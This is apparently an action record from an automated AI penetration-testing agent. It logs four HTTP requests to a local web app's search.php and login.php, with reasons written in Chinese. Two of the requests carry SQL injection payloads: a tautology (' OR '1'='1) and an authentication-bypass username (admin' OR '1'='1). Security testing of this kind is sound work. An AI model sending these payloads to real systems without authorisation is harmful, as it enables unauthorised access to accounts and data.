# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"search_normal_user","params":{"form":{"username":"admin"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"search.php 正常用户名基线，观察结果格式","tool_name":"do_http_request"},{"identifier":"search_sqli_tautology","params":{"form":{"username":"' OR '1'='1"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"search.php 用户名处布尔恒真注入测试","tool_name":"do_http_request"},{"identifier":"login_baseline_wrong","params":{"form":{"password":"wrongpass123","username":"admin"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"login.php 错误口令基线","tool_name":"do_http_request"},{"identifier":"login_sqli_bypass","params":{"form":{"password":"x","username":"admin' OR '1'='1"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"login.php 尝试 SQL 注入认证绕过","tool_name":"do_http_request"}],"identifier":"sqli_baseline_and_probe"}
```

